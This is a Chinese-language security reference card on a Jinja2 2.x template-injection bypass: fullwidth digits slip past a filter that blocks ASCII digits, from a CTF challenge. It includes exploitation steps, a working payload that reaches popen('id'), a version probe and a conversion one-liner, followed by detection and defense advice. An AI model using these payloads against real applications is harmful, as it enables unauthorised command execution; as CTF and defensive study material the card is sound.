---
id: web-python-ssti-jinja2-fullwidth-digit-index-bypass
title: Jinja2 2.x SSTI 数字黑名单绕过：全角数字替换子类索引（3.0+ 已失效）
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-fullwidth-digit-index-bypass
aliases:
- SSTI 全角数字绕过
- Jinja2 数字过滤绕过
- 全角数字替换 payload
- ctfshow web362 全角数字
- 子类索引全角数字
tags:
- jinja2
- ssti
- flask
- waf-bypass
- unicode
- digits
- fullwidth
- subclass-index
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V830
  verified_at: '2026-11-15T21:17:19+08:00'
  notes: '已对照原文全文与13张图核对：web362 过滤 ASCII 数字后用 half2full 将 __bases__[0]/[132] 替换为全角并读到 ctfshow flag，payload 与原文一致。版本边界已实测修正：Jinja2 2.11.3 接受全角数字（integer_re 为 (\d+_)*\d+，\d 匹配 Unicode 数字，int() 转换）；Jinja2 3.0.0/3.0.3/3.1.0/3.1.2 均报 TemplateSyntaxError: Invalid character in identifier（3.0 起十进制分支 [1-9](_?\d)*，全角数字落入标识符规则后 isidentifier() 失败），卡片标题/正文已从''3.1.2 已失效''改为''3.0+ 已失效''，staging 与 knowledge 同步。未验证点：未在原文 ctfshow 目标复跑（靶场已下线），未测试 2.10/2.12 等具体 2.x 小版本；原文未写 Jinja2 版本，未 set-versions；frontmatter 无 sources/source_url。dedup 推荐 new，与 length-arithmetic、bottle unicode 卡对比成立。'
---

## 一句话结论

当 Jinja2 SSTI 的 WAF/黑名单只过滤 ASCII 数字 `0-9` 时，可以把 payload 中的子类索引等数字替换为全角数字（`0-9` → `０-９`，如 `132` → `１３２`）；文章案例在 2022 年的 ctfshow 环境用该方式成功读取 flag。该手法依赖 Jinja2 版本：实测 Jinja2 2.11.3 接受全角数字，而 3.0.0/3.0.3/3.1.0/3.1.2 会把全角数字落入标识符校验并报 `TemplateSyntaxError: Invalid character in identifier`；使用前必须先在目标上确认数字词法是否接受全角数字。

## 原理

- **WAF 与模板引擎的字符集理解不一致**：WAF 常用 ASCII 正则 `[0-9]` 匹配数字并拦截，而 Unicode 中还有大量十进制数字字符（全角 `０-９` U+FF10–FF19、阿拉伯-印度数字 `٠-٩`、天城文 `०-९` 等）；WAF 只认 ASCII 时会放行这些字符。
- **Python 的 int() 接受 Unicode 数字**：`int('１２３')` 返回 `123`。Jinja2 2.11.3 的整数词法为 `(\d+_)*\d+`，Python 正则 `\d` 匹配 Unicode 十进制数字，全角数字因此被识别为整数 token，再由 `int()` 转成 ASCII 数字，子类索引可以正常求值。
- **版本差异**：文章 2022 年的 ctfshow 环境（常见 Jinja2 2.x）中，`{{"".__class__.__bases__[０].__subclasses__()[１３２]...}}` 可以执行并读出 flag。实测 Jinja2 2.11.3 接受全角数字；Jinja2 3.0.0 起整数词法改为 `[1-9](_?\d)*`/`0(_?0)*` 的十进制分支，全角数字不再匹配整数，转而被标识符规则匹配并在 `isidentifier()` 校验处失败，报 `Invalid character in identifier`；3.0.0、3.0.3、3.1.0、3.1.2 均复现，因此该绕过在 3.x 失效。
- **为什么仍值得记录**：大量老系统、CTF 靶场和锁定旧依赖的应用仍在 Jinja2 2.x；当 WAF 单独过滤数字而其他字符可用时，全角数字是最短路径之一。它是字符集层面的绕过，不需要构造数字表达式。
- **与长度算术绕过的区别**：长度算术（`'a'|length` 乘加）在任何版本都能构造数字，但 payload 更长、依赖过滤器；全角数字更短，但依赖旧版词法。

## 触发条件

- 目标存在 Jinja2/Flask SSTI，且 WAF/黑名单过滤 ASCII 数字 `0-9`，但未对 Unicode 数字做 NFKC 归一化或拦截。
- 目标 Jinja2 版本的数字词法接受全角数字（实测 2.11.3 接受；Jinja2 3.0.0 起不接受）。
- payload 的其他字符（引号、下划线、点、中括号等）未被同时过滤，或已用 `|attr`/`request` 等方式绕过。
- 需要有可索引的子类链（如 `__subclasses__()[132]`）或数字参数。

## 利用步骤

1. **确认 SSTI 与数字过滤**：先发 `{{7*7}}` 确认模板求值；再发 `{{７*７}}` 或 `{{"abc"[１]}}` 观察目标是否接受全角数字。
2. **判断版本/词法**：若 `{{"abc"[１]}}` 返回 `b`，说明数字词法接受全角数字，可继续；若报 `Invalid character in identifier` 或语法错误，说明目标为 Jinja2 3.0+，改用长度算术或 `%c` 等构造数字。
3. **替换数字**：把原 payload 中所有 ASCII 数字替换为对应全角字符（0→０、1→１……9→９），其余字符保持不变。
4. **执行**：用替换后的 payload 索引子类并调用 `popen`/`eval`/`open` 读取文件或执行命令。
5. **组合其他绕过**：若引号或下划线也被过滤，配合 `request.args/values`、`|attr`、`__getitem__`、Unicode/hex 转义等方法；全角数字只解决数字这一层。
6. **验证边界**：如果目标升级到 Jinja2 3.x，该 payload 失效，但其他绕过可能仍有效；不要把它当作通用免杀。

## PoC

```text
# 文章案例（旧版 Jinja2）：把所有索引数字换成全角
?name={{"".__class__.__bases__[０].__subclasses__()[１３２].__init__.__globals__['popen']('id').read()}}

# 等价的普通数字版本（用于对比）
?name={{"".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('id').read()}}
```

```python
# 本地版本探测：Jinja2 3.0.0+（含 3.1.2）会抛 TemplateSyntaxError: Invalid character in identifier
import jinja2
print(jinja2.Template('{{ "abc"[１] }}').render())
```

```text
# 替换脚本思路：只替换 payload 中的 ASCII 数字，避免影响字母/符号
# ''.join(chr(ord(c) + 0xFEE0) if '0' <= c <= '9' else c for c in payload)
```

## 变体与关联

- **Jinja2 3.x 的数字黑名单绕过**：用字符串 `|length` 乘加构造索引数字，见 [[web-python-ssti-jinja2-length-arithmetic-number-construction]]；本卡是旧版词法层的全角数字，二者互补。
- **全角/斜体 Unicode 标识符**：Bottle SimpleTemplate 用全角字母做 NFKC 归一化绕过字母黑名单，见 [[web-python-ssti-bottle-unicode-octal-walrus-bypass]]；本卡是全角数字替换整数索引，引擎与机制不同。
- **Unicode 数字伪造其他语法**：Fastjson `@type` 的 GhostBits 绕过使用具有数字属性的 Unicode 字符，见 [[web-java-deser-fastjson-waf-ghostbits-escape]]；思路相同，解析器不同。
- **其他 Unicode 数字类**：阿拉伯-印度数字、天城文数字等在旧版词法下可能同样可用；是否生效取决于目标 Jinja2 的词法正则，使用前先探测。
- **边界**：Jinja2 3.0.0 起已实测拒绝全角数字（3.0.0/3.0.3/3.1.0/3.1.2），2.11.3 可用；若目标同时过滤引号/下划线/点/中括号，需要叠加其他绕过。

## 检测与防御

- **WAF 归一化**：对模板输入先做 Unicode NFKC 归一化，再按 ASCII 规则匹配；拦截所有 Unicode 十进制数字类（`\p{Nd}`）出现在模板表达式数字位置的情况。
- **引擎升级**：升级到 Jinja2 3.x（3.0.0 起不再接受全角数字），并保持沙箱/白名单；但不要只依赖版本，仍需输入校验。
- **检测**：监控模板参数中的全角数字、阿拉伯-印度数字等异常字符；结合 SSTI 关键词（`__class__`、`subclasses`、`popen`）与请求长度做告警。
- **通用防御**：不把用户输入当模板渲染；必须渲染时使用沙箱与白名单，禁用危险属性/过滤器，限制出站与命令执行面。
